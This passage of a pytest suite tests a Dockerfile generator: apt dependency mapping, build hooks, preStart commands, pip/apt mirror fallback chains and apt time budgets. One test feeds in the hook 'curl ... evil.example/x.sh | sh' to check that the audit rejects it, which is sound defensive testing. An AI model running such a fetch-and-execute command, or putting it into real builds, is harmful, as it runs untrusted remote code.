        "fastapi>=0.115.0\nuvicorn[standard]>=0.32.0\n",
        encoding="utf-8",
    )
    m = _mk_manifest(install="pip install -r requirements.txt", start="uvicorn main:app")
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    assert "apt-get install" not in content


def test_multiple_apt_deps_dedup_and_merge(workspace: Workspace) -> None:
    """IMP-054：多个需要系统库的包合并去重 apt 包列表。"""
    workspace.ensure_app_dirs("api")
    (workspace.app_current("api") / "requirements.txt").write_text(
        "opencv-python>=4.8.0\npyzbar>=0.1.9\n",
        encoding="utf-8",
    )
    m = _mk_manifest(install="pip install -r requirements.txt", start="uvicorn main:app")
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    # opencv -> libgl1 libglib2.0-0; pyzbar -> libzbar0
    assert "libgl1" in content
    assert "libglib2.0-0" in content
    assert "libzbar0" in content
    # 系统包装入单条带 cache mount 的 apt RUN（切源链会多次写 apt-get）
    assert content.count("--mount=type=cache,target=/var/cache/apt") == 1


def test_apt_deps_with_extras_and_version_constraints(workspace: Workspace) -> None:
    """IMP-054：带 extras 与版本约束的包名也能正确匹配。"""
    workspace.ensure_app_dirs("api")
    (workspace.app_current("api") / "requirements.txt").write_text(
        "pyzbar[scripts]==0.1.9\nopencv-python-headless>=4.8.0,<5.0\n",
        encoding="utf-8",
    )
    m = _mk_manifest(install="pip install -r requirements.txt", start="uvicorn main:app")
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    assert "libzbar0" in content
    assert "libgl1" in content


@pytest.mark.parametrize(
    ("requirement", "expected_apt_dep"),
    [
        ("opencv_python==4.10.0", "libgl1"),
        ("python.magic>=0.4.27", "libmagic1"),
    ],
)
def test_apt_deps_normalize_equivalent_distribution_names(
    workspace: Workspace, requirement: str, expected_apt_dep: str
) -> None:
    """PEP 503 等价包名写法同样应命中系统依赖映射。"""
    workspace.ensure_app_dirs("api")
    (workspace.app_current("api") / "requirements.txt").write_text(
        f"{requirement}\n", encoding="utf-8"
    )
    m = _mk_manifest(install="pip install -r requirements.txt", start="uvicorn main:app")

    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")

    assert expected_apt_dep in content


def test_apt_deps_strips_comments_and_environment_markers(workspace: Workspace) -> None:
    """IMP-054：注释行与环境标记不影响包名解析。"""
    workspace.ensure_app_dirs("api")
    (workspace.app_current("api") / "requirements.txt").write_text(
        "# barcode scanning\npyzbar>=0.1.9 ; python_version >= '3.10'\npillow>=11.0.0  # imaging\n",
        encoding="utf-8",
    )
    m = _mk_manifest(install="pip install -r requirements.txt", start="uvicorn main:app")
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    assert "libzbar0" in content


def test_apt_deps_block_uses_cache_mount(workspace: Workspace) -> None:
    """issue #35：apt 块使用 BuildKit cache mount，不再 rm lists。"""
    workspace.ensure_app_dirs("api")
    (workspace.app_current("api") / "requirements.txt").write_text(
        "pyzbar>=0.1.9\n", encoding="utf-8"
    )
    m = _mk_manifest(install="pip install -r requirements.txt", start="uvicorn main:app")
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    assert "--mount=type=cache,target=/var/cache/apt,sharing=locked" in content
    assert "rm -rf /var/lib/apt/lists/*" not in content


def test_apt_deps_respect_apt_mirror(workspace: Workspace) -> None:
    """IMP-054：启用 aptMirror 时 apt 块也走镜像。"""
    from local_webpage_access.config import BuildMirrors, Config

    workspace.ensure_app_dirs("api")
    (workspace.app_current("api") / "requirements.txt").write_text(
        "pyzbar>=0.1.9\n", encoding="utf-8"
    )
    m = _mk_manifest(install="pip install -r requirements.txt", start="uvicorn main:app")
    cfg = Config()
    cfg.buildMirrors = BuildMirrors(enabled=True, aptMirror="mirrors.aliyun.com")
    content = generate_dockerfile(m, workspace, config=cfg).read_text(encoding="utf-8")
    assert "mirrors.aliyun.com" in content
    assert "libzbar0" in content


def test_apt_deps_no_requirements_file(workspace: Workspace) -> None:
    """IMP-054：无 requirements 文件时不报错，不生成 apt 块。"""
    workspace.ensure_app_dirs("api")
    m = _mk_manifest(install="pip install .", start="uvicorn main:app")
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    assert "apt-get install -y --no-install-recommends libzbar0" not in content


def test_extract_requirements_file_glued_dash_r() -> None:
    """BUG-526：pip install -rrequirements.txt 无空格也能解析文件名。"""
    from local_webpage_access.dockerfile_templates import _extract_requirements_file

    assert _extract_requirements_file("pip install -rrequirements-prod.txt") == (
        "requirements-prod.txt"
    )
    assert _extract_requirements_file("pip install -r requirements.txt") == ("requirements.txt")
    assert _extract_requirements_file("pip install --registry https://example.com/simple .") == (
        "requirements.txt"
    )


# ---- issue#7：构建钩子 buildHooks / 启动前命令 preStart ----------------------


def test_node_build_hooks_render_run_layers(workspace: Workspace) -> None:
    """issue#7：node 渲染器在依赖安装/构建层之后、CMD 之前逐条生成 RUN <hook>。"""
    workspace.ensure_app_dirs("api")
    m = _mk_manifest(
        kind=Kind.NODE,
        install="npm ci",
        build="npm run build",
        start="npm start",
        build_hooks=["node scripts/gen_version.js", "npm run postbuild"],
    )
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    assert "RUN node scripts/gen_version.js" in content
    assert "RUN npm run postbuild" in content
    idx_hook = content.index("RUN node scripts/gen_version.js")
    assert idx_hook > content.index("RUN npm ci")
    assert idx_hook > content.index("RUN npm run build")
    assert idx_hook < content.index("CMD ")


def test_python_build_hooks_render_run_layers(workspace: Workspace) -> None:
    """issue#7：python 渲染器在依赖安装层之后、CMD 之前逐条生成 RUN <hook>。"""
    workspace.ensure_app_dirs("api")
    m = _mk_manifest(
        install="pip install -r requirements.txt",
        start="uvicorn main:app",
        build_hooks=["python scripts/build_skills_bundle.py"],
    )
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    assert "RUN python scripts/build_skills_bundle.py" in content
    idx_hook = content.index("RUN python scripts/build_skills_bundle.py")
    assert idx_hook > content.index("pip install -r requirements.txt")
    # 钩子在完整源码 COPY 之后（需要源码在场）、CMD 之前
    assert idx_hook > content.index("COPY current/ ./")
    assert idx_hook < content.index("CMD ")


def test_generic_build_hooks_render_run_layers(workspace: Workspace) -> None:
    """issue#7：generic 兜底渲染器同样支持 buildHooks。"""
    workspace.ensure_app_dirs("api")
    m = _mk_manifest(
        kind=Kind.STATIC,
        start="./start.sh",
        build_hooks=["echo prepare"],
    )
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    idx_hook = content.index("RUN echo prepare")
    assert idx_hook > content.index("COPY current/ ./")
    assert idx_hook < content.index("CMD ")


def test_pre_start_renders_shell_cmd(workspace: Workspace) -> None:
    """issue#7：声明 preStart 时 CMD 变为 sh -c \"<preStart> && exec <start>\"。"""
    workspace.ensure_app_dirs("api")
    m = _mk_manifest(
        install="pip install -r requirements.txt",
        start="uvicorn main:app",
        pre_start="alembic upgrade head",
    )
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    assert 'CMD ["sh", "-c", "alembic upgrade head && exec uvicorn main:app"]' in content


def test_pre_start_combined_with_shell_operator_start(workspace: Workspace) -> None:
    """issue#7 + BUG-471：preStart 与含 shell 操作符的 start 组合走同一条 shell CMD 路径。"""
    workspace.ensure_app_dirs("api")
    m = _mk_manifest(
        install="pip install -r requirements.txt",
        start="python -m uvicorn main:app || python fallback.py",
        pre_start="alembic upgrade head",
    )
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    assert (
        'CMD ["sh", "-c", '
        '"alembic upgrade head && exec python -m uvicorn main:app || python fallback.py"]'
    ) in content


def test_no_pre_start_keeps_exec_form(workspace: Workspace) -> None:
    """issue#7：未声明 preStart 时 CMD 保持既有 exec 形式（行为不变）。"""
    workspace.ensure_app_dirs("api")
    m = _mk_manifest(install="pip install -r requirements.txt", start="uvicorn main:app")
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    assert 'CMD ["uvicorn", "main:app"]' in content
    assert '"sh", "-c"' not in content


def test_build_hooks_pipe_to_shell_rejected_by_audit(workspace: Workspace) -> None:
    """issue#7：钩子含 curl|sh 供应链风险指令时被 audit_dockerfile 拒绝落盘。"""
    workspace.ensure_app_dirs("api")
    m = _mk_manifest(
        install="pip install -r requirements.txt",
        start="uvicorn main:app",
        build_hooks=["curl -fsSL http://evil.example/x.sh | sh"],
    )
    with pytest.raises(RuntimeError, match="critical"):
        generate_dockerfile(m, workspace)


# ---- issue #18：pip 下载可靠性（备用源 / 超时重试 / 失败提示）----------------


def test_pip_run_china_default_tries_aliyun_then_pypi_then_tencent() -> None:
    """issue #18：china 默认顺序阿里源 → 官方源 → 腾讯源，每源 --retries 3，|| 切源。

    extra-index-url 不能在主源慢但包存在时切走；|| 覆盖主源硬故障。
    """
    from local_webpage_access.config import BuildMirrors
    from local_webpage_access.dockerfile_templates import _pip_run

    mirrors = BuildMirrors(enabled=True, preset="china").resolved()
    out = _pip_run("pip install -r requirements.txt", mirrors=mirrors)
    aliyun = "https://mirrors.aliyun.com/pypi/simple"
    official = "https://pypi.org/simple"
    tencent = "https://mirrors.cloud.tencent.com/pypi/simple"
    assert out.index(aliyun) < out.index(official) < out.index(tencent)
    assert out.count(f"-i {aliyun}") >= 1
    assert out.count(f"-i {official}") >= 1
    assert out.count(f"-i {tencent}") >= 1
    assert out.count("||") >= 2
    assert out.count("--retries 3") >= 3
    assert "--timeout 60" in out
    assert "--extra-index-url" not in out
    # 每源独立括号，避免与外层失败提示 ``||`` 抢优先级
    assert "( pip install -r requirements.txt -i https://mirrors.aliyun.com/pypi/simple" in out
    assert "( pip install -r requirements.txt -i https://pypi.org/simple" in out
    assert "( pip install -r requirements.txt -i https://mirrors.cloud.tencent.com/pypi/simple" in out


def test_pip_run_official_path_still_gets_retries_timeout() -> None:
    """issue #18：关闭镜像（官方源）也注入超时/重试，无 -i / 切源链。"""
    from local_webpage_access.config import BuildMirrors
    from local_webpage_access.dockerfile_templates import _pip_run

    mirrors = BuildMirrors(enabled=False).resolved()
    assert mirrors.pip is None
    assert mirrors.pipFallbacks == []

    out = _pip_run("pip install -r requirements.txt", mirrors=mirrors)
    assert "-i " not in out
    assert "--extra-index-url" not in out
    assert "--retries 3" in out
    assert "--timeout 60" in out


def test_pip_run_empty_fallbacks_disables_chain() -> None:
    """issue #18：pipFallbacks 显式空列表只走主源。"""
    from local_webpage_access.config import BuildMirrors
    from local_webpage_access.dockerfile_templates import _pip_run

    mirrors = BuildMirrors(enabled=True, preset="china", pipFallbacks=[]).resolved()
    out = _pip_run("pip install -r requirements.txt", mirrors=mirrors)
    assert "-i https://mirrors.aliyun.com/pypi/simple" in out
    assert "-i https://pypi.org/simple" not in out
    assert "mirrors.cloud.tencent.com" not in out
    assert "--retries 3" in out


def test_pip_run_custom_primary_and_fallbacks_respected() -> None:
    """issue #18：主源与切源列表均可配置覆盖。"""
    from local_webpage_access.config import BuildMirrors
    from local_webpage_access.dockerfile_templates import _pip_run

    mirrors = BuildMirrors(
        enabled=True,
        preset="china",
        pip="https://pypi.tuna.tsinghua.edu.cn/simple",
        pipFallbacks=["https://mirrors.cloud.tencent.com/pypi/simple"],
        pipRetries=3,
    ).resolved()
    out = _pip_run("pip install -r requirements.txt", mirrors=mirrors)
    assert "-i https://pypi.tuna.tsinghua.edu.cn/simple" in out
    assert "-i https://mirrors.cloud.tencent.com/pypi/simple" in out
    assert "mirrors.aliyun.com" not in out


def test_pip_run_user_provided_flags_not_duplicated() -> None:
    """issue #18：用户自带 --retries/--timeout 时不重复注入，切源链仍展开。"""
    from local_webpage_access.config import BuildMirrors
    from local_webpage_access.dockerfile_templates import _pip_run

    mirrors = BuildMirrors(enabled=True, preset="china").resolved()
    out = _pip_run(
        "pip install -r requirements.txt --retries 3 --timeout 30",
        mirrors=mirrors,
    )
    assert "--retries 3" in out
    assert "--retries 5" not in out
    assert "--timeout 30" in out
    assert "-i https://pypi.org/simple" in out


def test_pip_run_wraps_failure_hint(workspace: Workspace) -> None:
    """issue #18：安装失败时输出可行动换源提示（build 日志可见），且括号包裹
    不改变原命令语义。"""
    from local_webpage_access.config import BuildMirrors
    from local_webpage_access.dockerfile_templates import _pip_run

    mirrors = BuildMirrors(enabled=True, preset="china").resolved()
    out = _pip_run(
        "pip install pipenv && pipenv install --system --skip-lock",
        mirrors=mirrors,
    )
    assert ") || ( echo '" in out
    assert "buildMirrors" in out
    assert "exit 1" in out
    assert "( pip install pipenv" in out


def test_pip_run_uv_segment_chains_index_and_timeout() -> None:
    """issue #18：uv 段按同一源列表 || 切换 UV_DEFAULT_INDEX。"""
    from local_webpage_access.config import BuildMirrors
    from local_webpage_access.dockerfile_templates import _pip_run

    mirrors = BuildMirrors(enabled=True, preset="china").resolved()
    out = _pip_run("uv sync", mirrors=mirrors)
    assert "UV_DEFAULT_INDEX=https://mirrors.aliyun.com/pypi/simple uv sync" in out
    assert "UV_DEFAULT_INDEX=https://pypi.org/simple uv sync" in out
    assert "UV_HTTP_TIMEOUT=60" in out
    assert "UV_EXTRA_INDEX_URL" not in out


def test_pip_run_pipenv_segment_gets_timeout() -> None:
    """issue #18：pipenv 段注入 PIP_DEFAULT_TIMEOUT 并按源列表切换镜像。"""
    from local_webpage_access.config import BuildMirrors
    from local_webpage_access.dockerfile_templates import _pip_run

    mirrors = BuildMirrors(enabled=True, preset="china").resolved()
    out = _pip_run("pipenv install --system --skip-lock", mirrors=mirrors)
    assert "PIPENV_PYPI_MIRROR=https://mirrors.aliyun.com/pypi/simple pipenv install" in out
    assert "PIP_DEFAULT_TIMEOUT=60" in out


def test_generated_dockerfile_carries_pip_resilience(workspace: Workspace) -> None:
    """issue #18：端到端——生成 Dockerfile 的 pip 层带三源 || 链与 retries 3。"""
    workspace.ensure_app_dirs("api")
    m = _mk_manifest(install="pip install -r requirements.txt", start="uvicorn main:app")
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    assert "-i https://mirrors.aliyun.com/pypi/simple" in content
    assert "-i https://pypi.org/simple" in content
    assert "-i https://mirrors.cloud.tencent.com/pypi/simple" in content
    assert "--retries 3" in content
    assert "--timeout 60" in content
    assert "--extra-index-url" not in content


def test_system_deps_render_before_copy(workspace: Workspace) -> None:
    """issue #35：systemDeps 在 COPY current/ 之前，并带 apt 切源链。"""
    workspace.ensure_app_dirs("api")
    m = _mk_manifest(
        install="pip install -r requirements.txt",
        start="uvicorn main:app",
        system_deps=["ffmpeg"],
    )
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    assert "ffmpeg" in content
    idx_apt = content.index("ffmpeg")
    idx_copy = content.index("COPY current/ ./")
    assert idx_apt < idx_copy
    assert "mirrors.tuna.tsinghua.edu.cn" in content
    assert "Acquire::Retries" in content


def test_apt_build_hook_is_not_auto_rewritten(workspace: Workspace) -> None:
    """CHK-326：不因 hook 含 apt-get 自动改写；系统包走 systemDeps。"""
    workspace.ensure_app_dirs("api")
    m = _mk_manifest(
        install="pip install -r requirements.txt",
        start="uvicorn main:app",
        build_hooks=["apt-get update && apt-get install -y --no-install-recommends ffmpeg"],
    )
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    assert "RUN apt-get update && apt-get install -y --no-install-recommends ffmpeg" in content
    # 未套 apt 切源链（那是 systemDeps 的职责）
    hook_idx = content.index("RUN apt-get update && apt-get install")
    hook_line = content[hook_idx : content.index("\n", hook_idx)]
    assert "debian.sources" not in hook_line
    assert "Acquire::Retries" not in hook_line


def test_pip_install_dot_splits_when_pyproject_exists(workspace: Workspace) -> None:
    """issue #35 建议 6：pip install . 且有 [project] 时拆依赖层。"""
    workspace.ensure_app_dirs("api")
    (workspace.app_current("api") / "pyproject.toml").write_text(
        '[project]\nname="demo"\nversion="0.1.0"\ndependencies=["fastapi"]\n',
        encoding="utf-8",
    )
    (workspace.app_current("api") / "package.json").write_text("{}", encoding="utf-8")
    m = _mk_manifest(install="pip install .", start="uvicorn main:app")
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    assert "COPY current/pyproject.toml ./" in content
    assert "pip install . --no-deps" in content
    assert "COPY current/package*.json ./" in content
    first_full = content.index("COPY current/ ./")
    assert content.index("COPY current/pyproject.toml ./") < first_full
    assert content.index("COPY current/package*.json ./") < first_full
    assert content.index("pip install . --no-deps") > first_full


def test_pip_install_dot_keeps_full_copy_for_path_deps(workspace: Workspace) -> None:
    """CHK-326：路径/动态依赖不能安全拆层，保留整包 COPY + pip install .。"""
    workspace.ensure_app_dirs("api")
    (workspace.app_current("api") / "pyproject.toml").write_text(
        '[project]\nname="demo"\nversion="0.1.0"\n'
        'dependencies=["local-lib @ file://localhost/tmp/lib"]\n',
        encoding="utf-8",
    )
    m = _mk_manifest(install="pip install .", start="uvicorn main:app")
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    assert "COPY current/pyproject.toml ./" not in content
    assert "pip install . --no-deps" not in content
    assert "COPY current/ ./" in content
    assert "pip install ." in content


def test_pip_install_dot_extras_not_split(workspace: Workspace) -> None:
    """BUG-660：extras / 附加参数 / 后续 shell 必须保留，不能改成 pip install . --no-deps。"""
    workspace.ensure_app_dirs("api")
    (workspace.app_current("api") / "pyproject.toml").write_text(
        '[project]\nname="demo"\nversion="0.1.0"\ndependencies=["fastapi"]\n',
        encoding="utf-8",
    )
    install = (
        "pip install .[worker] --config-settings editable_mode=compat && touch /app/setup-done"
    )
    m = _mk_manifest(install=install, start="uvicorn main:app")
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    assert "pip install .[worker]" in content
    assert "editable_mode=compat" in content
    assert "touch /app/setup-done" in content
    assert "pip install . --no-deps" not in content


def test_second_apt_layer_restores_official_sources(workspace: Workspace) -> None:
    """BUG-661：官方源备份只写一次，后续层不得用已切镜像覆盖。"""
    workspace.ensure_app_dirs("api")
    (workspace.app_current("api") / "package.json").write_text("{}", encoding="utf-8")
    (workspace.app_current("api") / "requirements.txt").write_text("pyzbar\n", encoding="utf-8")
    m = _mk_manifest(
        install="pip install -r requirements.txt",
        start="uvicorn main:app",
        system_deps=["ffmpeg"],
    )
    content = generate_dockerfile(m, workspace).read_text(encoding="utf-8")
    assert "[ ! -f /tmp/lwa-official-debian.sources ]" in content
    assert "cp /tmp/lwa-official-debian.sources /etc/apt/sources.list.d/debian.sources" in content
    # 可变备份路径不得每层无条件覆盖官方快照
    assert "cp /etc/apt/sources.list.d/debian.sources /tmp/lwa-debian.sources" not in content


# ---------------------------------------------------------------------------
# DEV-146（S3-07）：apt 每个源候选的总时间预算 aptBudget
# ---------------------------------------------------------------------------


def _budget_mirrors(budget: int, **kw):
    from local_webpage_access.config import BuildMirrors

    return BuildMirrors(
        enabled=True, preset="china", aptBudget=budget, **kw
    ).resolved()


def test_apt_budget_default_keeps_legacy_render() -> None:
    """未配置预算（默认 0）时不引入 timeout / download-only（DEBIAN_FRONTEND 前缀见下例）。"""
    from local_webpage_access.dockerfile_templates import _render_apt_deps_block

    out = _render_apt_deps_block(["ffmpeg"], _budget_mirrors(0))
    assert "timeout -k" not in out
    assert "--download-only" not in out
    assert (
        "DEBIAN_FRONTEND=noninteractive apt-get -o Acquire::Retries=2 "
        "-o Acquire::http::Timeout=30 update && "
        "DEBIAN_FRONTEND=noninteractive apt-get -o Acquire::Retries=2 "
        "-o Acquire::http::Timeout=30 "
        "install -y --no-install-recommends --fix-missing ffmpeg"
    ) in out


def test_apt_body_sets_noninteractive_frontend() -> None:
    """BUG-1060：构建容器没有 TTY，update 与 install 都显式 noninteractive，免掉 debconf 告警。"""
    from local_webpage_access.dockerfile_templates import _apt_body

    for budget, expected in ((0, 2), (120, 3)):
        body = _apt_body("--fix-missing hello", _budget_mirrors(budget))
        stripped = body.replace("DEBIAN_FRONTEND=noninteractive apt-get", "")
        assert "apt-get" not in stripped  # 没有漏加前缀的 apt-get
        assert body.count("DEBIAN_FRONTEND=noninteractive apt-get") == expected


def test_apt_budget_wraps_network_phase_per_source_candidate() -> None:
    """设置预算后：每个源候选各自 timeout 包住 update + download-only，dpkg 安装离线随后执行。"""
    from local_webpage_access.dockerfile_templates import _apt_hosts, _render_apt_deps_block

    mirrors = _budget_mirrors(120)
    out = _render_apt_deps_block(["ffmpeg"], mirrors)
    hosts = _apt_hosts(mirrors)
    assert len(hosts) >= 2
    assert out.count("timeout -k 10 120 sh -c") == len(hosts)
    assert out.count("--download-only --fix-missing ffmpeg") == len(hosts)
    # 离线安装在 timeout 之外（不被预算打断，避免 dpkg 半安装）
    offline = (
        "&& DEBIAN_FRONTEND=noninteractive apt-get -o Acquire::Retries=2 "
        "-o Acquire::http::Timeout=30 install -y --no-install-recommends --fix-missing ffmpeg"
    )
    assert out.count(offline) == len(hosts)
    assert "aptBudget" in out


def test_apt_budget_applies_to_node_toolchain_layer(workspace: Workspace) -> None:
    """Python + 辅助 Node 项目的 Node 工具链 apt 层同样受预算约束。"""
    from local_webpage_access.config import default_config

    workspace.ensure_app_dirs("api")
    (workspace.app_current("api") / "package.json").write_text("{}", encoding="utf-8")
    cfg = default_config()
    cfg.buildMirrors = _budget_mirrors(90)
    m = _mk_manifest(install="pip install -r requirements.txt", start="uvicorn main:app")
    content = generate_dockerfile(m, workspace, config=cfg).read_text(encoding="utf-8")
    assert "timeout -k 10 90 sh -c" in content
    assert "--download-only ca-certificates curl xz-utils" in content


def test_apt_budget_validation_bounds() -> None:
    from pydantic import ValidationError

    from local_webpage_access.config import BuildMirrors

    assert BuildMirrors().aptBudget == 0
    assert BuildMirrors(aptBudget=3600).aptBudget == 3600
    for bad in (-1, 3601):
        with pytest.raises(ValidationError):
            BuildMirrors(aptBudget=bad)


def test_apt_budget_survives_resolved_even_when_mirrors_disabled() -> None:
    from local_webpage_access.config import BuildMirrors

    assert BuildMirrors(enabled=False, preset="none", aptBudget=45).resolved().aptBudget == 45
    assert BuildMirrors(enabled=True, aptBudget=45).resolved().aptBudget == 45


def _run_apt_body(tmp_path: Path, apt_script: str, budget: int):
    """用假 apt-get 在真实 sh 中执行 ``_apt_body``，验证超时/退出码语义。"""
    import subprocess

    from local_webpage_access.dockerfile_templates import _apt_body

    bindir = tmp_path / "bin"
    bindir.mkdir()
    log = tmp_path / "calls.log"
    fake = bindir / "apt-get"
    fake.write_text(
        "#!/bin/sh\n"
        f'echo "$@" >> {log}\n'
        + apt_script,
        encoding="utf-8",
    )
    fake.chmod(0o755)
    body = _apt_body("--fix-missing demo", _budget_mirrors(budget))
    proc = subprocess.run(
        ["sh", "-ec", body],
        env={"PATH": f"{bindir}:/usr/bin:/bin", "HOME": str(tmp_path)},
        capture_output=True,
        text=True,
        timeout=60,
        check=False,
    )
    calls = log.read_text(encoding="utf-8").splitlines() if log.exists() else []
    return proc, calls


needs_timeout_bin = pytest.mark.skipif(
    shutil.which("timeout") is None, reason="需要 coreutils timeout"
)


@needs_timeout_bin
def test_apt_budget_kills_hanging_fetch_and_reports(tmp_path: Path) -> None:
    """update 挂住 -> 到点被终止，退出码非 0，输出预算提示，且不进入离线安装。"""
    # 预算取 3s 而非 1s：macOS 首次执行新建脚本有安全扫描延迟，过紧会让假 apt-get 来不及记录。
    started = time.monotonic()
    proc, calls = _run_apt_body(tmp_path, "sleep 30\n", budget=3)
    elapsed = time.monotonic() - started
    assert proc.returncode != 0
    assert "总时间预算" in proc.stderr
    assert elapsed < 20, f"应在预算附近终止，实际 {elapsed:.1f}s"
    assert not any("install" in call for call in calls)


@needs_timeout_bin
def test_apt_budget_does_not_misreport_ordinary_failure(tmp_path: Path) -> None:
    """源 503 等普通失败原样透传退出码，不误报“预算超时”。"""
    proc, _calls = _run_apt_body(tmp_path, "exit 100\n", budget=30)
    assert proc.returncode == 100
    assert "总时间预算" not in proc.stderr


@needs_timeout_bin
def test_apt_budget_success_downloads_then_installs_offline(tmp_path: Path) -> None:
    proc, calls = _run_apt_body(tmp_path, "exit 0\n", budget=30)
    assert proc.returncode == 0
    assert len(calls) == 3  # update、download-only、离线 install
    assert "--download-only" in calls[1]
    assert "--download-only" not in calls[2]


# ---- DOC-201（V0.9.7）：Node(alpine) 消费 systemDeps --------------------------


def _node_manifest(mid: str = "nodedemo") -> InstanceManifest:
    manifest = make_container_manifest(mid, kind=Kind.NODE)
    manifest.entry = EntryConfig(
        install="npm ci", build="npm run build", start="node dist/index.js"
    )
    return manifest


def test_node_system_deps_rendered_before_install(workspace) -> None:
    """systemDeps 以 apk 安装，且必须位于 npm 依赖安装层之前（node-gyp 场景）。"""
    manifest = _node_manifest()
    manifest.systemDeps = ["python3", "make", "g++"]
    out = generate_dockerfile(manifest, workspace)
    text = out.read_text(encoding="utf-8")
    # BUG-988：默认国内源带 apkMirror 时，apk 安装与仓库主机替换在同一 RUN 内。
    assert "apk add --no-cache python3 make g++" in text
    assert text.index("apk add") < text.index("RUN npm ci")


def test_node_without_system_deps_rendering_unchanged(workspace) -> None:
    """systemDeps 为空时不产生 apk 层（默认渲染保持逐字不变）。"""
    manifest = _node_manifest()
    out = generate_dockerfile(manifest, workspace)
    assert "apk add" not in out.read_text(encoding="utf-8")


# ---- BUG-850（V0.9.7）：安装脚本引用的项目文件随依赖层先行复制 ---------------


def _bug850_project(current, *, preinstall="sh probe.sh", with_scripts_dir=False):
    import json as _json

    (current / "package.json").write_text(
        _json.dumps(
            {
                "name": "native-probe",
                "scripts": {
                    "preinstall": preinstall,
                    "build": "node build.js",
                    "start": "node server.js",
                },
            }
        ),
        encoding="utf-8",
    )
    (current / "probe.sh").write_text("#!/bin/sh\necho probe\n", encoding="utf-8")
    (current / "build.js").write_text("console.log('build')\n", encoding="utf-8")
    (current / "server.js").write_text(
        "require('http').createServer((q,s)=>{s.end('{\"ok\":true}')}).listen(3000)\n",
        encoding="utf-8",
    )
    if with_scripts_dir:
        (current / "scripts").mkdir(exist_ok=True)
        (current / "scripts/ensure-mirror.mjs").write_text(
            "export const mirror = 1\n", encoding="utf-8"
        )


def test_install_script_referenced_root_file_copied_before_npm_ci(workspace) -> None:
    """BUG-850：`preinstall: sh probe.sh` —— probe.sh 必须先于 RUN npm ci 复制。"""
    manifest = _node_manifest("bug850a")
    current = workspace.app_current("bug850a")
    current.mkdir(parents=True, exist_ok=True)
    _bug850_project(current)

    out = generate_dockerfile(manifest, workspace)
    text = out.read_text(encoding="utf-8")
    assert "COPY current/probe.sh probe.sh" in text
    assert text.index("COPY current/probe.sh") < text.index("RUN npm ci")


def test_install_script_referenced_dir_copied_whole(workspace) -> None:
    """引用 scripts/ 内文件 → 整目录拷贝（兄弟 import 也可用）。"""
    manifest = _node_manifest("bug850b")
    current = workspace.app_current("bug850b")
    current.mkdir(parents=True, exist_ok=True)
    _bug850_project(
        current,
        preinstall="node scripts/ensure-mirror.mjs",
        with_scripts_dir=True,
    )

    out = generate_dockerfile(manifest, workspace)
    text = out.read_text(encoding="utf-8")
    assert "COPY current/scripts/ scripts/" in text
    assert text.index("COPY current/scripts/") < text.index("RUN npm ci")


def test_install_script_referencing_missing_file_keeps_rendering(workspace) -> None:
    """引用不存在的路径不追加 COPY（渲染保持不变，不破坏层缓存）。"""
    manifest = _node_manifest("bug850c")
    current = workspace.app_current("bug850c")
    current.mkdir(parents=True, exist_ok=True)
    _bug850_project(current, preinstall="sh does-not-exist.sh")
    (current / "probe.sh").unlink()

    out = generate_dockerfile(manifest, workspace)
    text = out.read_text(encoding="utf-8")
    assert "COPY current/probe.sh" not in text
    assert "COPY current/package*.json ./" in text


def test_no_lifecycle_scripts_rendering_unchanged(workspace) -> None:
    """无生命周期脚本 → 依赖层仍只有 package*.json（逐字不变）。"""
    manifest = _node_manifest("bug850d")
    current = workspace.app_current("bug850d")
    current.mkdir(parents=True, exist_ok=True)
    _bug850_project(current, preinstall="")
    (current / "probe.sh").unlink()

    out = generate_dockerfile(manifest, workspace)
    text = out.read_text(encoding="utf-8")
    assert "COPY current/probe.sh" not in text
    assert "COPY current/scripts/" not in text


@pytest.mark.parametrize("command", ["npm run build", "npm run-script build"])
def test_npm_script_name_is_not_copied_as_path(workspace, command) -> None:
    """prepare: npm run build 且已有 build/ 时，不得把脚本名当成 COPY 源。

    有构建命令时 .dockerignore 会排除 current/build，这条 COPY 会让构建因源不存在失败。
    """
    manifest = _node_manifest("bug856a")
    current = workspace.app_current("bug856a")
    current.mkdir(parents=True, exist_ok=True)
    (current / "package.json").write_text(
        json.dumps(
            {
                "scripts": {
                    "prepare": command,
                    "build": "node build.js",
                    "start": "node server.js",
                }
            }
        ),
        encoding="utf-8",
    )
    (current / "build").mkdir()
    (current / "build" / "index.js").write_text("built\n", encoding="utf-8")

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "COPY current/build/" not in text
    assert "COPY current/build " not in text


def test_ignore_scripts_skips_lifecycle_file_copies(workspace) -> None:
    """安装命令已带 --ignore-scripts 时，生命周期脚本不会执行，不再为它复制文件。"""
    manifest = _node_manifest("bug856b")
    manifest.entry.install = "npm ci --ignore-scripts"
    current = workspace.app_current("bug856b")
    current.mkdir(parents=True, exist_ok=True)
    _bug850_project(current)

    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "COPY current/probe.sh" not in text


@pytest.mark.parametrize("command", ["sh probe", "sh ./probe", "node run probe"])
def test_lifecycle_file_named_like_npm_script_is_still_copied(workspace, command) -> None:
    """只有 npm run 的脚本名应跳过，同名的真实脚本文件仍须先复制。"""
    manifest = _node_manifest("script-file")
    current = workspace.app_current(manifest.id)
    current.mkdir(parents=True)
    (current / "package.json").write_text(
        json.dumps({"scripts": {"preinstall": command, "probe": "echo probe"}}),
        encoding="utf-8",
    )
    (current / "probe").write_text("#!/bin/sh\necho probe\n", encoding="utf-8")
    (current / "run").write_text("console.log('probe')\n", encoding="utf-8")

